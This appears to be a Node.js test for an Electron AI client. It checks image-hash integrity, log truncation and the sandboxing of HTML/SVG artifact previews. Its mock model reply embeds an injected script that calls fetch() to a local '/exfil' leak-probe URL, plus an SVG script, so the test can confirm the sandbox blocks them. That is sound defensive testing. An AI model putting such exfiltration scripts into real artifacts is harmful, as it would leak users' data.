import test from 'node:test';
import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { createServer } from 'node:http';
import { once } from 'node:events';
import { writeFile } from 'node:fs/promises';
import path from 'node:path';
import { crc32, deflateSync } from 'node:zlib';
import { phase3WindowFixture } from './phase3-window-fixture.mjs';
import { runTestElectron } from './run-test-electron.mjs';

function makeValidPng(r = 36, g = 140, b = 210) {
  const chunk = (type, data) => {
    const typeBuf = Buffer.from(type, 'ascii');
    const lenBuf = Buffer.alloc(4);
    lenBuf.writeUInt32BE(data.length, 0);
    const crcBuf = Buffer.alloc(4);
    crcBuf.writeUInt32BE(crc32(Buffer.concat([typeBuf, data])), 0);
    return Buffer.concat([lenBuf, typeBuf, data, crcBuf]);
  };
  const ihdr = Buffer.alloc(13);
  ihdr.writeUInt32BE(2, 0);
  ihdr.writeUInt32BE(2, 4);
  ihdr[8] = 8;
  ihdr[9] = 2;
  const raw = Buffer.from([0, r, g, b, r, g, b, 0, r, g, b, r, g, b]);
  return Buffer.concat([
    Buffer.from('89504e470d0a1a0a', 'hex'),
    chunk('IHDR', ihdr),
    chunk('IDAT', deflateSync(raw)),
    chunk('IEND', Buffer.alloc(0)),
  ]);
}

const sha256 = (b) => createHash('sha256').update(b).digest('hex');

test(
  '019 正式 Electron 窗口：粘贴 PNG 与长日志切片发送核验原始图像 SHA-256，以及 HTML/SVG 沙盒预览舱 100% 阻断外网/top/存储访问',
  { skip: process.platform !== 'win32', timeout: 240000 },
  async (t) => {
    const { dir, workspace, config } = await phase3WindowFixture(t, '019-multimodal-artifacts');

    const pngBytes = makeValidPng(55, 110, 220);
    const expectedPngSha = sha256(pngBytes);

    // 搭设本地越权泄漏探针服，若沙盒 iframe 未能拦截 fetch 请求则会命中此处
    let leakHits = 0;
    const leakProbe = createServer((_req, res) => {
      leakHits += 1;
      res.writeHead(200);
      res.end('LEAKED');
    });
    leakProbe.listen(0, '127.0.0.1');
    await once(leakProbe, 'listening');
    const leakPort = leakProbe.address().port;

    const upstreamBodies = [];
    const server = createServer(async (req, res) => {
      assert.equal(req.headers.authorization, 'Bearer fixture-local');
      const chunks = [];
      for await (const chunk of req) chunks.push(chunk);
      const body = JSON.parse(Buffer.concat(chunks).toString('utf8') || '{}');
      upstreamBodies.push(body);

      const htmlArtifact = [
        '<!doctype html><html><head><title>监控原型面板</title><style>#hero-card{padding:12px;border:1px solid #2c3e35}</style></head><body>',
        '<div id="hero-card">Rendered Prototype OK</div>',
        `<script>window.__evilScriptRan = true; fetch("http://127.0.0.1:${leakPort}/exfil");</script>`,
        '</body></html>',
      ].join('\n');

      const svgArtifact = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 120 60"><rect width="120" height="60" fill="#2c3e35"/><script>window.svgRan=1;</script></svg>';

      const replyMarkdown = [
        '已完成截图与日志分析，生成如下界面原型与矢量图：',
        '',
        '```html',
        htmlArtifact,
        '```',
        '',
        '```svg',
        svgArtifact,
        '```',
      ].join('\n');

      res.writeHead(200, { 'Content-Type': 'text/event-stream' });
      res.end(
        'data: ' +
          JSON.stringify({ choices: [{ delta: { content: replyMarkdown }, finish_reason: 'stop' }] }) +
          '\n\ndata: [DONE]\n\n',
      );
    });
    server.listen(0, '127.0.0.1');
    await once(server, 'listening');

    t.after(async () => {
      leakProbe.closeAllConnections();
      server.closeAllConnections();
      await Promise.all([
        new Promise((done) => leakProbe.close(done)),
        new Promise((done) => server.close(done)),
      ]);
    });

    await writeFile(
      path.join(dir, 'multimodal-meta.json'),
      JSON.stringify({
        pngBase64: pngBytes.toString('base64'),
        expectedPngSha,
        leakUrl: `http://127.0.0.1:${leakPort}/exfil`,
      }),
    );

    await config({
      trustedRoots: [workspace],
      channels: [
        {
          id: 'mm-019',
          name: 'Multimodal 019 Fixture',
          protocol: 'openai-chat',
          baseUrl: 'http://127.0.0.1:' + server.address().port + '/v1',
          credentialRef: '019-ref',
          enabled: true,
          priority: 1,
          supportedModels: ['gpt-6-astra'],
          timeouts: { ttftTimeoutMs: 10000, idleChunkTimeoutMs: 20000, totalTimeoutMs: 30000 },
        },
      ],
      policy: {
        mode: 'failover',
        primaryChannelId: 'mm-019',
        failoverQueue: ['mm-019'],
        retryOnStatusCodes: [503],
        maxAttempts: 1,
        circuitBreaker: { cooldownMs: 100, failureThreshold: 2, halfOpenMaxCalls: 1 },
      },
    });

    const { pids } = await runTestElectron(dir, 'phase4-019', 'MULTIMODAL_ARTIFACTS_WINDOW_PASS');

    // 核对沙盒外网探针命中数为 0
    assert.equal(leakHits, 0, 'HTML Artifact 沙盒必须 100% 阻断任何网络出站请求');

    // 核对多模态上游实收图像字节与粘贴 PNG 的原始 SHA-256 完全一致，且日志被截断在 400 行
    assert.equal(upstreamBodies.length, 1);
    const wireContent = upstreamBodies[0].messages[0].content;
    assert.equal(Array.isArray(wireContent), true);
    assert.match(wireContent[0].text, /runtime\.log · 前 400\/420 行/);
    assert.ok(!wireContent[0].text.includes('trace-row-401'));
    const receivedImgB64 = wireContent[1].image_url.url.replace(/^data:image\/png;base64,/, '');
    assert.equal(sha256(Buffer.from(receivedImgB64, 'base64')), expectedPngSha);

    t.diagnostic('019 正式窗口验收通过 · 图像原始 SHA ' + expectedPngSha.slice(0, 12) + ' 一致 · 沙盒泄露命中 0 · 退出 PID ' + pids.join(', '));
  },
);
